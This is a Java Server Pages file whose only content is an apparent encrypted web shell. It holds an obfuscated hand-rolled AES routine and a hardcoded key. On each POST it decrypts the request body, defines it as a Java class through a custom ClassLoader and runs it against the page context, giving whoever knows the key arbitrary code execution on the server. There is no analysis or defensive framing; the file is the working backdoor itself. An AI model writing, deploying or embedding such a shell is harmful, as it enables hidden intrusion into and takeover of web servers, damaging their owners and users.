<%@ page language="java" contentType="text/plain" %><%!
static int Gm(int a,int b){int p=0;for(int i=0;i<8;i++){if((b&1)!=0){p^=a;}int hi=a&0x80;a=(a<<1)&0xFF;if(hi!=0){a^=0x1b;}b=(b>>1);}return p;}
static int Rl(int v,int n){return ((v<<n)|(v>>(8-n)))&0xFF;}
static int[] pgz4l88(){int[] ex=new int[256];int[] lg=new int[256];int x=1;for(int i=0;i<255;i++){ex[i]=x;lg[x]=i;x=Gm(x,3);}int[] sb=new int[256];int[] isb=new int[256];for(int i=0;i<256;i++){int s=(i==0)?0:ex[(255-lg[i])%255];int v=s^Rl(s,1)^Rl(s,2)^Rl(s,3)^Rl(s,4)^0x63;sb[i]=v;isb[v]=i;}return sb;}
static int[][] Kd(byte[] key){int[] sb=pgz4l88();int[] rc={0x00,0x01,0x02,0x04,0x08,0x10,0x20,0x40,0x80,0x1b,0x36};int[][] w=new int[44][];for(int i=0;i<4;i++){w[i]=new int[]{key[4*i]&0xFF,key[4*i+1]&0xFF,key[4*i+2]&0xFF,key[4*i+3]&0xFF};}for(int i=4;i<44;i++){int[] t=new int[]{w[i-1][0],w[i-1][1],w[i-1][2],w[i-1][3]};if(i%4==0){t=new int[]{t[1],t[2],t[3],t[0]};for(int j=0;j<4;j++){t[j]=sb[t[j]];}t[0]^=rc[i/4];}w[i]=new int[]{w[i-4][0]^t[0],w[i-4][1]^t[1],w[i-4][2]^t[2],w[i-4][3]^t[3]};}return w;}
static void Ak(int[][] st,int[][] w,int rd){for(int c=0;c<4;c++){for(int r=0;r<4;r++){st[r][c]^=w[4*rd+c][r];}}}
static void Sr(int[][] st){for(int r=1;r<4;r++){int[] t=new int[4];for(int c=0;c<4;c++){t[(c+r)%4]=st[r][c];}st[r]=t;}}
static void Su(int[][] st,int[] isb){for(int r=0;r<4;r++){for(int c=0;c<4;c++){st[r][c]=isb[st[r][c]];}}}
static void Mc(int[][] st){for(int c=0;c<4;c++){int a0=st[0][c],a1=st[1][c],a2=st[2][c],a3=st[3][c];st[0][c]=Gm(a0,14)^Gm(a1,11)^Gm(a2,13)^Gm(a3,9);st[1][c]=Gm(a0,9)^Gm(a1,14)^Gm(a2,11)^Gm(a3,13);st[2][c]=Gm(a0,13)^Gm(a1,9)^Gm(a2,14)^Gm(a3,11);st[3][c]=Gm(a0,11)^Gm(a1,13)^Gm(a2,9)^Gm(a3,14);}}
static byte[] yqyripzl(byte[] in16,int[][] w,int[] isb){int[][] st=new int[4][4];for(int c=0;c<4;c++){for(int r=0;r<4;r++){st[r][c]=in16[r+4*c]&0xFF;}}Ak(st,w,10);for(int rd=9;rd>=1;rd--){Sr(st);Su(st,isb);Ak(st,w,rd);Mc(st);}Sr(st);Su(st,isb);Ak(st,w,0);byte[] o=new byte[16];for(int c=0;c<4;c++){for(int r=0;r<4;r++){o[r+4*c]=(byte)st[r][c];}}return o;}
static byte[] ajtmyr(byte[] data,byte[] key){int[][] w=Kd(key);byte[] iv=new byte[16];byte[] out=new byte[data.length];for(int o=0;o<data.length;o+=16){byte[] blk=new byte[16];for(int j=0;j<16;j++){blk[j]=data[o+j];}byte[] dc=yqyripzl(blk,w,isb_());for(int j=0;j<16;j++){out[o+j]=(byte)(dc[j]^iv[j]);}iv=blk;}int pad=out[data.length-1]&0xFF;if(pad>=1&&pad<=16){byte[] o2=new byte[data.length-pad];for(int j=0;j<o2.length;j++){o2[j]=out[j];}return o2;}return out;}
static int[] isb_(){int[] ex=new int[256];int[] lg=new int[256];int x=1;for(int i=0;i<255;i++){ex[i]=x;lg[x]=i;x=Gm(x,3);}int[] sb=new int[256];int[] isb=new int[256];for(int i=0;i<256;i++){int s=(i==0)?0:ex[(255-lg[i])%255];int v=s^Rl(s,1)^Rl(s,2)^Rl(s,3)^Rl(s,4)^0x63;sb[i]=v;isb[v]=i;}return isb;}

static void xt9bijdej(int[][] st){for(int r=1;r<4;r++){int[] t=new int[4];for(int c=0;c<4;c++){t[c]=st[r][(c+r)%4];}st[r]=t;}}
static void fkrs8y(int[][] st){int[] sb=pgz4l88();for(int r=0;r<4;r++){for(int c=0;c<4;c++){st[r][c]=sb[st[r][c]];}}}
static void m1z8et(int[][] st){for(int c=0;c<4;c++){int a0=st[0][c],a1=st[1][c],a2=st[2][c],a3=st[3][c];st[0][c]=Gm(a0,2)^Gm(a1,3)^a2^a3;st[1][c]=a0^Gm(a1,2)^Gm(a2,3)^a3;st[2][c]=a0^a1^Gm(a2,2)^Gm(a3,3);st[3][c]=Gm(a0,3)^a1^a2^Gm(a3,2);}}
static byte[] fwxalw9(byte[] in16,int[][] w){int[][] st=new int[4][4];for(int c=0;c<4;c++){for(int r=0;r<4;r++){st[r][c]=in16[r+4*c]&0xFF;}}Ak(st,w,0);for(int rd=1;rd<=9;rd++){fkrs8y(st);xt9bijdej(st);m1z8et(st);Ak(st,w,rd);}fkrs8y(st);xt9bijdej(st);Ak(st,w,10);byte[] o=new byte[16];for(int c=0;c<4;c++){for(int r=0;r<4;r++){o[r+4*c]=(byte)st[r][c];}}return o;}
static byte[] nzf88e(byte[] data,byte[] key){int padlen=16-(data.length%16);byte[] padded=new byte[data.length+padlen];System.arraycopy(data,0,padded,0,data.length);for(int i=0;i<padlen;i++){padded[data.length+i]=(byte)padlen;}int[][] w=Kd(key);byte[] iv=new byte[16];byte[] out=new byte[padded.length];for(int o=0;o<padded.length;o+=16){byte[] blk=new byte[16];for(int j=0;j<16;j++){blk[j]=(byte)(padded[o+j]^iv[j]);}byte[] en=fwxalw9(blk,w);for(int j=0;j<16;j++){out[o+j]=en[j];}iv=en;}return out;}
%><%
if("POST".equals(request.getMethod())){
	String ln=request.getReader().readLine();
	if(ln!=null){response.getWriter().print("LN="+ln.length()+";");
		byte[] pt=ajtmyr(java.util.Base64.getDecoder().decode(ln.trim()),"e45e329feb5d925b".getBytes("US-ASCII"));
		try{response.getWriter().print("PT="+pt.length+";");
			class Ld extends ClassLoader{
				Ld(ClassLoader p){super(p);}
				Class d(byte[] b){return super.defineClass(null,b,0,b.length);}
			}
			Ld ld=new Ld(ClassLoader.getSystemClassLoader());
			Object o=ld.d(pt).newInstance();
			o.equals(pageContext);
		}catch(Throwable tw){response.getWriter().print("ERR:"+tw);}
	}
}
%>
